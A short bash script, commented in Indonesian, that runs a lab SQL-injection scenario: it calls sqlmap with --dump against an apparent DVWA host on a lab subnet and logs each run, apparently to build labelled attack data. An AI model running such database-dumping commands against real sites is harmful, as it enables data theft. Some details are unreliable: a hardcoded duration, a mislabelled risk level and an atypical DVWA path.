#!/bin/bash
# sqli.sh — Skenario S2: SQL injection pada DVWA
# attack_type: web_sqli
# expected_severity: high
# Ulangi: 8×
# Alat: sqlmap
# Jalankan: LAB_ACK=I_AM_IN_THE_LAB ./lab/scripts/sqli.sh

set -euo pipefail

# Safety check - require LAB_ACK
if [ -z "$LAB_ACK" ] || [ "$LAB_ACK" != "I_AM_IN_THE_LAB" ]; then
    echo "DITOLAK: Set LAB_ACK=I_AM_IN_THE_LAB sebelum menjalankan skrip ini."
    exit 1
fi

# Source safety check
source "$(dirname "$0")/safety.sh"

# Target dan alat bisa di-override via env, tapi harus dalam subnet lab
TARGET="${TARGET:-172.28.0.20}"
TOOL="${TOOL:-sqlmap}"

# Record start time
START_TS=$(date -u +"%Y-%m-%dT%H:%M:%SZ")

# Jalankan sqlmap injection test
# --batch: non-interactive, --level 3: level menengah, --risk 1: risk sedang
# --technique: auto, --dump: dump database
sqlmap_output=$(python3 sqlmap.py -u "http://$TARGET/dvwa/vulnerability.php?id=1" --batch --level 3 --risk 1 --technique=auto --dump 2>&1 || true)

# Record end time
END_TS=$(date -u +"%Y-%m-%dT%H:%M:%SZ")

# Duration estimate: sqlmap biasanya butuh 10-40 detik
DURATION_SECONDS=25

# Tulis ke attack_log.jsonl
RUN_ID="sqli-$(date +%s)"
cat >> data/raw/attack_log.jsonl <<EOF
{"run_id":"$RUN_ID","attack_type":"web_sqli","expected_severity":"high","src_ip":"172.28.0.10","dst_ip":"$TARGET","start_ts":"$START_TS","end_ts":"$END_TS","tool":"$TOOL","notes":"SQL injection dengan sqlmap level 3, teknik auto"}
EOF

echo "SQL injection selesai. Run ID: $RUN_ID"